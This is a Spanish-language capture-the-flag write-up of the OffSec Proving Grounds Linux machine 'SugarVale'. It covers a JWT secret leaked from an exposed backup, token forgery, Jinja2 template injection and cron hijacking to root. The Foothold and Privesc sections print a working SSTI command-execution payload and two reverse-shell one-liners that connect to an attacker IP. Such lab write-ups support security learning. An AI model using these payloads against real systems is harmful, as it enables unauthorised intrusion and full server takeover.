---
icon: linux
---

# SugarVale

### Resumen

#### Detalles

| Campo                 | Detalle                  |
| --------------------- | ------------------------ |
| **Nombre**            | SugarVale                |
| **Sistema Operativo** | Linux                    |
| **Plataforma**        | Proving Grounds (OffSec) |
| **Fecha**             | 07/12/2026               |
| **IP Objetivo**       | 192.168.143.220          |

#### Executive Summary

La máquina **SugarVale** es un servidor web Linux que se comprometió por completo a partir de una aplicación web Flask con varios fallos de configuración encadenados. El punto de entrada fue un directorio `/backups/` listado en `robots.txt` y accesible sin autenticación, que exponía el fichero `.env` de la aplicación con el secreto de firma de los JWT (`sweetsauce`).

Con ese secreto se falsificó un token de sesión con el rol `admin`, lo que dio acceso al panel de administración. La función de previsualización de anuncios del panel era vulnerable a **Server-Side Template Injection** en **Jinja2**, lo que permitió ejecutar comandos en el servidor y obtener una reverse shell como el usuario `appsvc`.

Para la escalada, el script `/opt/ledger/backup/logrotate.sh` era propiedad de root pero escribible por el grupo `appsvc`, y root lo ejecutaba periódicamente desde cron. Se sustituyó su contenido por una reverse shell y se obtuvo acceso como **root**.

**Impacto:** compromiso total del servidor, incluyendo acceso como root, debido a la exposición de ficheros de configuración con secretos, el uso de un secreto JWT débil, la renderización de entrada del usuario como plantilla y permisos de escritura indebidos sobre un script ejecutado por root.

#### Técnicas

* Information Disclosure (robots.txt, /backups/.env)
* JWT Forgery (weak HS256 secret)
* Server-Side Template Injection (Jinja2)
* Cron Job Hijacking (writable logrotate.sh)

### Information Gathering

#### Port Scanning

##### TCP

Port discovering y detección de servicios y versiones

```bash
sudo nmap -sSCV -Pn -n --max-rate 5000 -p- -vv 192.168.143.220
```

| Puerto | Servicio | Versión                                                        |
| ------ | -------- | -------------------------------------------------------------- |
| 22/tcp | ssh      | OpenSSH 9.6p1 Ubuntu 3ubuntu13.14 (Ubuntu Linux; protocol 2.0) |
| 80/tcp | http     | nginx 1.24.0 (Ubuntu)                                          |

#### Enumeration

##### Web

Identificación de tecnologías del sitio

```bash
whatweb http://192.168.143.220
```

```
http://192.168.143.220 [200 OK] Country[RESERVED][ZZ], HTML5, HTTPServer[Ubuntu Linux][nginx/1.24.0 (Ubuntu)], IP[192.168.143.220], Title[SugarVale Sweets], nginx[1.24.0]
```

La web permitía el registro de usuarios. Se registró el usuario `test:test` y se accedió a la sección de cuenta, con edición del nombre y subida de avatar.

<figure><img src="../../../.gitbook/assets/Sección de cuenta tras registrar el usuario test.png" alt="Sección de cuenta tras registrar el usuario test"><figcaption><p>Sección de cuenta tras registrar el usuario test</p></figcaption></figure>

* El fichero `robots.txt` revelaba dos rutas: `/admin` y `/backups/`

<figure><img src="../../../.gitbook/assets/Contenido de robots.txt.png" alt="Contenido de robots.txt"><figcaption><p>Contenido de robots.txt</p></figcaption></figure>

* `/admin` era un panel de administración con su propio formulario de login

<figure><img src="../../../.gitbook/assets/Login del panel de administración en -admin.png" alt="Login del panel de administración en /admin"><figcaption><p>Login del panel de administración en /admin</p></figcaption></figure>

* `/backups/` permitía listar contenido y exponía los ficheros `.env` y `config.json`

<figure><img src="../../../.gitbook/assets/Listado del directorio -backups-.png" alt="Listado del directorio /backups/"><figcaption><p>Listado del directorio /backups/</p></figcaption></figure>

**Ficheros descargados**:

`.env`, con el secreto de firma de los JWT y el usuario administrador:

<figure><img src="../../../.gitbook/assets/Fichero .env con el JWT_SECRET.png" alt="Fichero .env con el JWT_SECRET"><figcaption><p>Fichero .env con el JWT_SECRET</p></figcaption></figure>

`config.json`, que confirmaba el algoritmo `HS256` para los JWT:

<figure><img src="../../../.gitbook/assets/Fichero config.json con el algoritmo HS256.png" alt="Fichero config.json con el algoritmo HS256"><figcaption><p>Fichero config.json con el algoritmo HS256</p></figcaption></figure>

**Resultado:** Se obtiene el secreto JWT `sweetsauce` y se identifica que la sesión de la aplicación se basa en tokens firmados con `HS256`.

### Explotación

#### Foothold

* **Vulnerabilidades:** Information Disclosure (`.env` expuesto en `/backups/`) > JWT Forgery (secreto débil) + Server-Side Template Injection (Jinja2)
* **Exploit:** `Burp Suite`, `jwt.io`
* **Procedimiento:**

1. **Se captura el token de sesión**: al interceptar una petición autenticada con Burp se observa la cookie `sv_token`, un JWT.

<figure><img src="../../../.gitbook/assets/Cookie sv_token interceptada en Burp.png" alt="Cookie sv_token interceptada en Burp"><figcaption><p>Cookie sv_token interceptada en Burp</p></figcaption></figure>

2. **Se decodifica y valida el JWT con el secreto filtrado**: el payload contiene el claim `role` con valor `user`, y la firma se verifica correctamente con `sweetsauce`.

<figure><img src="../../../.gitbook/assets/JWT decodificado y firma verificada con sweetsauce.png" alt="JWT decodificado y firma verificada con sweetsauce"><figcaption><p>JWT decodificado y firma verificada con sweetsauce</p></figcaption></figure>

Se confirmó que el secreto `sweetsauce` firma los tokens de la aplicación.

3. **JWT Forgery**: se cambia el claim `role` a `admin` y se vuelve a firmar el token con el mismo secreto.

<figure><img src="../../../.gitbook/assets/JWT re-firmado con role admin.png" alt="JWT re-firmado con role admin"><figcaption><p>JWT re-firmado con role admin</p></figcaption></figure>

4. **Se accede al panel de administración**: sustituyendo la cookie `sv_token` por el token falsificado, `/admin` muestra el **Admin Dashboard** con una función de previsualización de anuncios.

<figure><img src="../../../.gitbook/assets/Admin Dashboard con la previsualización de anuncios.png" alt="Admin Dashboard con la previsualización de anuncios"><figcaption><p>Admin Dashboard con la previsualización de anuncios</p></figcaption></figure>

5. **Se prueba la previsualización**: el mensaje se renderiza sin sanitizar, interpretando HTML (vulnerable a XSS). Esto indicaba que la entrada se insertaba directamente en la respuesta, así que se probó inyección de plantillas.

<figure><img src="../../../.gitbook/assets/HTML interpretado en la previsualización.png" alt="HTML interpretado en la previsualización"><figcaption><p>HTML interpretado en la previsualización</p></figcaption></figure>

6. **Server-Side Template Injection**: la expresión `{{1+1}}` se evalúa y devuelve `2`.

<figure><img src="../../../.gitbook/assets/SSTI {{1+1}} se evalúa como 2.png" alt="SSTI: {{1+1}} se evalúa como 2"><figcaption><p>SSTI: {{1+1}} se evalúa como 2</p></figcaption></figure>

Se confirma que el motor es Jinja2 (Flask) leyendo la configuración:

```
{{config}}
```

```
<Config {'DEBUG': False, 'TESTING': False, ..., 'SECRET_KEY': 'sugarvale_secret', ...}>
```

Se obtuvo la `SECRET_KEY` de Flask: `sugarvale_secret`

7. **Se consigue RCE** a través del objeto `lipsum`:

```
{{lipsum.__globals__['os'].popen('id').read()}}
```

```
uid=1001(appsvc) gid=1001(appsvc) groups=1001(appsvc)
```

8. **Reverse shell**: se lanza una reverse shell en Python desde el SSTI.

```bash
# Máquina atacante
rlwrap -Acr nc -lvnp 9401
```

```
# Payload en el campo Message
{{lipsum.__globals__['os'].popen('export RHOST="192.168.45.172";export RPORT=9401;python -c \'import sys,socket,os,pty;s=socket.socket();s.connect((os.getenv("RHOST"),int(os.getenv("RPORT"))));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/sh")\'').read()}}
```

<figure><img src="../../../.gitbook/assets/Reverse shell como appsvc.png" alt="Reverse shell como appsvc"><figcaption><p>Reverse shell como appsvc</p></figcaption></figure>

Se obtuvo una shell como `appsvc` en `/opt/ledgerlight`.

* **Evidencia:** (`local.txt`)

<figure><img src="../../../.gitbook/assets/Flag local.txt.png" alt="Flag local.txt"><figcaption><p>Flag local.txt</p></figcaption></figure>

#### Privesc

* **Vulnerabilidad:** Cron Job Hijacking (script ejecutado por root y escribible por el grupo `appsvc`)
* **Procedimiento:**

1. **Se identifica el script vulnerable**: `/opt/ledger/backup/logrotate.sh` es propiedad de root pero el grupo `appsvc` tiene permisos de escritura. El propio script indica que root lo ejecuta desde cron.

```bash
cat /opt/ledger/backup/logrotate.sh
```

```
#!/bin/bash
# writable by appsvc (bad); executed by root from cron
/usr/bin/find /var/log -type f -name "*.log" -mtime +7 -delete
```

<figure><img src="../../../.gitbook/assets/Permisos de logrotate.sh.png" alt="Permisos de logrotate.sh"><figcaption><p>Permisos de logrotate.sh</p></figcaption></figure>

2. **Se sustituye el contenido del script por una reverse shell** y se espera a la siguiente ejecución del cron.

```bash
# Máquina víctima
echo '/bin/bash -i >& /dev/tcp/192.168.45.172/9402 0>&1' > logrotate.sh
```

```bash
# Máquina atacante
rlwrap -Acr nc -lvnp 9402
```

<figure><img src="../../../.gitbook/assets/Reverse shell como root.png" alt="Reverse shell como root"><figcaption><p>Reverse shell como root</p></figcaption></figure>

Se obtuvo una shell como `root`.

* **Evidencia:** (`proof.txt`)

<figure><img src="../../../.gitbook/assets/Flag proof.txt.png" alt="Flag proof.txt"><figcaption><p>Flag proof.txt</p></figcaption></figure>
